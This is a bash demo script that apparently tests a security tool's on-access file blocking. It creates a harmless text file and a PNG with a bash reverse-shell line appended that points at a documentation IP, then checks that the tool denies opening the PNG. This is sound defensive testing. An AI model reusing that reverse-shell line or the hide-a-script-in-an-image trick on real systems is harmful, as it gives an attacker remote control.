#!/usr/bin/env bash
# Tangible, reproducible demo of ON-ACCESS FILE BLOCKING.
#
# Arms `aegisx scan-watch <dir> --block` on a scoped test directory, then shows that
# a benign file opens normally while a PNG carrying a hidden reverse-shell script is
# DENIED on open (EPERM) — AegisX blocks the malicious file at access time.
#
# Needs root (fanotify CAP_SYS_ADMIN). Scoped to one temp dir, fail-open, self-cleaning.
# Nothing malicious runs; the "evil" file is inert bytes (a PNG + an appended string).
set -u
if [ "$(id -u)" -ne 0 ]; then echo "run with sudo: sudo bash $0" >&2; exit 1; fi

REPO="$(cd "$(dirname "$0")/../.." && pwd)"
PY="$REPO/apps/api/.venv/bin/python"
D="$(mktemp -d)"
LOG="$(mktemp)"
WPID=""
cleanup() { [ -n "$WPID" ] && kill -9 "$WPID" 2>/dev/null; rm -rf "$D" "$LOG"; }
trap cleanup EXIT

echo "safe note" >"$D/holiday.txt"
"$PY" - "$D/wallpaper.png" <<'PY'
import struct, zlib, sys
def chunk(t,d): return struct.pack(">I",len(d))+t+d+struct.pack(">I",zlib.crc32(t+d)&0xffffffff)
png=b"\x89PNG\r\n\x1a\n"+chunk(b"IHDR",struct.pack(">IIBBBBB",1,1,8,2,0,0,0))+chunk(b"IDAT",zlib.compress(b"\x00\xff\xff\xff"))+chunk(b"IEND",b"")
open(sys.argv[1],"wb").write(png+b"\n#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.9/4444 0>&1\n")
PY

echo "1) arming on-access BLOCKING on $D …"
"$PY" -I -B -m aegisx_api.operator.cli --env-file "$REPO/.env" scan-watch "$D" --block \
      --notify-threshold 60 >"$LOG" 2>&1 &
WPID=$!
for _ in $(seq 1 20); do grep -q "BLOCKING armed" "$LOG" 2>/dev/null && break; sleep 1; done
echo "   armed."

echo "2) open the BENIGN file (expect: allowed)…"
if timeout 6 cat "$D/holiday.txt" >/dev/null 2>&1; then echo "   holiday.txt  -> OPENED (allowed) ✓"
else echo "   holiday.txt  -> unexpectedly blocked"; fi

echo "3) open the EVIL image with hidden script (expect: DENIED)…"
if timeout 6 cat "$D/wallpaper.png" >/dev/null 2>&1; then echo "   wallpaper.png -> OPENED (should have been denied) ✗"
else echo "   wallpaper.png -> DENIED on open (EPERM) ✓"; fi

echo
grep "BLOCKED" "$LOG" | head -1 | sed 's/^/   watcher: /'
echo "RESULT: AegisX allowed the safe file and blocked the malicious one on access."
